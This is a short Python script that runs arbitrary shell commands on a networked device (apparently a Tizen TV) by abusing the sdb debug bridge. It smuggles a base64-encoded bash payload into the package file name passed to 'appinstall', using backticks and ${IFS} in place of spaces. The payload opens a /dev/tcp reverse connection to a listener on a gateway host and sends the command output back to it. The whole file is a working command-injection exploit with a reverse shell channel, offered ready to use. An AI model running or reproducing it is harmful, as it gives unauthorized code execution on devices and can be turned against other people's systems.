#!/usr/bin/env python3
"""Run a shell command on the LSP9T (uid 901 via sdb appinstall injection); print output. Accept before waiting for sdb."""
import base64, socket, subprocess, secrets, sys
SERIAL='192.168.10.242:26101'
SDB='/root/.openclaw/workspace/projects/sdb-termux/bin/sdb'
GW='192.168.10.4'

def run(cmd, timeout=40):
    srv=socket.socket(); srv.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR,1); srv.bind(('0.0.0.0',0)); srv.listen(1)
    port=srv.getsockname()[1]
    tok=secrets.token_hex(4)
    inner=f"exec 3<>/dev/tcp/{GW}/{port}; ( {cmd} ) >&3 2>&3; exec 3>&-"
    script=f"/bin/mkdir /tmp/s-{tok} 2>/dev/null&&{{ {inner};}}"
    inj=f"new2.tpk`printf${{IFS}}%s${{IFS}}{base64.b64encode(script.encode()).decode()}|base64${{IFS}}-d|bash`.tpk"
    arg='0 appinstall tpk '+inj
    if len(arg) > 500:
        sys.stderr.write('WARN: injection arg %d > 500 bytes (may hang sdbd)\n' % len(arg))
    p=subprocess.Popen([SDB,'-s',SERIAL,'shell',arg], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
    srv.settimeout(timeout)
    out=b''
    try:
        c,_=srv.accept(); c.settimeout(8)
        while True:
            d=c.recv(65536)
            if not d: break
            out+=d
        c.close()
    except Exception:
        pass
    srv.close()
    try: p.wait(timeout=5)
    except Exception: p.kill()
    return out

if __name__=='__main__':
    cmd=' '.join(sys.argv[1:]) if len(sys.argv)>1 else sys.stdin.read()
    sys.stdout.buffer.write(run(cmd))
